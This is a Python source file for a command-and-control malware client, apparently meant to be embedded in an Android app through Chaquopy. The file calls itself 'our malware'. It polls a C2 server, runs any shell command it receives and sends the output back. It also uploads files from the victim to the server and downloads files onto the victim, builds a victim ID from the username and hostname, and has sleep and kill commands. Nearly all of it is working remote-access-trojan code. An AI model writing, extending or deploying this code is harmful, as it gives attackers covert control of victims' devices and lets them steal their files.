# For both Windows and Linux/Android builds (cross-platform compatibility)
from time import time, sleep
from requests import get, post, put, exceptions
from subprocess import run, PIPE, STDOUT
from encryption import cipher
from settings import (PORT, CMD_REQUEST, CWD_RESPONSE, RESPONSE, RESPONSE_KEY, C2_SERVER, DELAY, PROXY, HEADER,
                      FILE_REQUEST, FILE_SEND)

# For Android/Linux (Linux-like) - Cross-platform import
import os
import platform  # Built-in fallback for non-Linux

# For a Linux/Android OS, obtain unique identifying information
try:
    # Try uname for Linux/Android
    client = (os.getenv("LOGNAME", "android") + "@" + os.uname().nodename + "@" + str(time()))
except AttributeError:
    # Fallback for Windows/other
    client = (os.getenv("USERNAME", "Unknown_Username") + "@" + os.getenv("COMPUTERNAME", "Unknown_Computername") + "@" + str(time()))

print(f"DEBUG: Client ID created: {client}")  # Log for debugging (Logcat on Android)

# UTF-8 encode the client first to be able to encrypt it, but then we must decode it after the encryption
encrypted_client = cipher.encrypt(client.encode()).decode()
print(f"DEBUG: Encrypted client ID: {encrypted_client[:50]}...")  # Partial log for security

def post_to_server(message: str, response_path=RESPONSE):
    """ Function to encrypt data and then post it to the c2 server. Accepts a message and a response path (optional) as arguments."""
    try:
        # Byte encode the message and then encrypt it before posting
        encrypted_message = cipher.encrypt(message.encode())
        url = f"http://{C2_SERVER}:{PORT}{response_path}"
        print(f"DEBUG: Posting to {url}")  # Log URL for debugging
        
        response = post(url, data={RESPONSE_KEY: encrypted_message},
                        headers=HEADER, proxies=PROXY)  # No timeout as requested
        print(f"DEBUG: POST status: {response.status_code}")  # Log response
        return response.status_code == 200  # Return success flag
    except exceptions.RequestException as e:
        print(f"DEBUG: POST error: {str(e)}")  # Log error
        return False

def main():
    """ Main loop for Chaquopy call from Java - with improved error handling, no timeout """
    print("DEBUG: Starting main loop")  # Confirm start
    # Try an HTTP GET request to the c2 server and retrieve a command; if it fails, keep trying forever
    while True:
        try:
            url = f"http://{C2_SERVER}:{PORT}{CMD_REQUEST}{encrypted_client}"
            print(f"DEBUG: GET request to {url}")  # Log URL for debugging
            
            response = get(url, headers=HEADER, proxies=PROXY)  # No timeout as requested
            print(f"Status: {response.status_code}")  # Log to Android Logcat
            # If we get a 404 status code from the server, raise an exception
            if response.status_code == 404:
                raise exceptions.RequestException("Server not ready for this client")
        except exceptions.RequestException as e:
            print(f"DEBUG: GET error: {str(e)}")  # Log specific error
            sleep(DELAY)
            continue

        # Retrieve the command via the decrypted and decoded content of the response object
        try:
            command = cipher.decrypt(response.content).decode()
            print(f"DEBUG: Received command: {command}")  # Log command for debugging
        except Exception as e:
            print(f"DEBUG: Decrypt error: {str(e)}")
            sleep(DELAY)
            continue

        # If the command starts with 'cd ', slice out directory and chdir to it
        if command.startswith("cd "):
            directory = command[3:]
            try:
                os.chdir(directory)  # Use os.chdir for consistency
                print(f"DEBUG: Changed dir to {os.getcwd()}")
                post_to_server(os.getcwd(), CWD_RESPONSE)
            except FileNotFoundError:
                post_to_server(f"{directory} was not found.\n")
            except NotADirectoryError:
                post_to_server(f"{directory} is not a directory.\n")
            except PermissionError:
                post_to_server(f"You do not have permissions to access {directory}.\n")
            except OSError as e:
                post_to_server(f"OS error: {str(e)}\n")
                print(f"DEBUG: OS error in chdir: {str(e)}")
            else:
                pass  # Success handled above

        # The "client kill" command will shut down our malware; make sure we have persistence!
        elif command.startswith("client kill"):
            post_to_server(f"{client} has been killed.\n")
            print("DEBUG: Kill command received - exiting main loop")
            return  # Exit main() instead of exit() to not kill the entire app

        # The "client sleep SECONDS" command will silence our malware for a set amount of time
        elif command.startswith("client sleep "):
            try:
                parts = command.split()
                if len(parts) < 3:
                    raise IndexError("Missing delay value")
                delay_val = float(parts[2])
                if delay_val < 0:
                    raise ValueError("Negative delay")
            except (IndexError, ValueError) as e:
                post_to_server("You must enter in a positive number for the amount of time to sleep in seconds.\n")
                print(f"DEBUG: Sleep parse error: {str(e)}")
            else:
                post_to_server(f"{client} will sleep for {delay_val} seconds.\n")
                print(f"DEBUG: Sleeping for {delay_val}s")
                sleep(delay_val)
                post_to_server(f"{client} is now awake.\n")
                print("DEBUG: Awake after sleep")

        # The "client download FILENAME" command allows us to transfer files to the client from our c2 server
        elif command.startswith("client download"):
            filename = None
            try:
                filepath = command.split()[2]
                filename = filepath.replace("\\", "/").rsplit("/", 1)[-1]
                encrypted_filepath = cipher.encrypt(filepath.encode()).decode()
                with get(f"http://{C2_SERVER}:{PORT}{FILE_REQUEST}{encrypted_filepath}", stream=True, headers=HEADER, proxies=PROXY) as resp:
                    if resp.status_code == 200:
                        with open(filename, "wb") as file_handle:
                            file_handle.write(cipher.decrypt(resp.content))
                        post_to_server(f"{filename} is now on {client}.\n")
                    else:
                        post_to_server(f"File {filepath} not found on server.\n")
            except IndexError:
                post_to_server("You must enter the filename to download.\n")
            except (FileNotFoundError, PermissionError, OSError) as e:
                post_to_server(f"Unable to write {filename} to disk on {client}: {str(e)}\n")
                print(f"DEBUG: Download error: {str(e)}")

        # The "client upload FILENAME" command allows us to push files from the client to our c2 server
        elif command.startswith("client upload"):
            filepath = None
            try:
                filepath = command.split()[2]
                filename = filepath.replace("\\", "/").rsplit("/", 1)[-1]
                encrypted_filename = cipher.encrypt(filename.encode()).decode()
                with open(filepath, "rb") as file_handle:
                    encrypted_file = cipher.encrypt(file_handle.read())
                    put(f"http://{C2_SERVER}:{PORT}{FILE_SEND}/{encrypted_filename}", data=encrypted_file, headers=HEADER, proxies=PROXY)
                post_to_server(f"{filename} uploaded from {client} to server.\n")
            except IndexError:
                post_to_server("You must enter the filepath to upload.\n")
            except (FileNotFoundError, PermissionError, OSError) as e:
                post_to_server(f"Unable to access {filepath} on {client}: {str(e)}\n")
                print(f"DEBUG: Upload error: {str(e)}")

        # Else, run our operating system command and send the output to the c2 server
        else:
            try:
                print(f"DEBUG: Executing command: {command}")  # Log before run
                command_output = run(command, shell=True, stdout=PIPE, stderr=STDOUT).stdout  # No timeout in run as requested
                output_str = command_output.decode('utf-8', errors='ignore')  # Safe decode
                print(f"DEBUG: Command output length: {len(output_str)} chars")
                post_to_server(output_str)
            except Exception as e:
                error_msg = f"Command execution error: {str(e)}\n"
                post_to_server(error_msg)
                print(f"DEBUG: Command error: {str(e)}")

        sleep(DELAY)  # Delay after command

if __name__ == "__main__":
    main()  # Run if called directly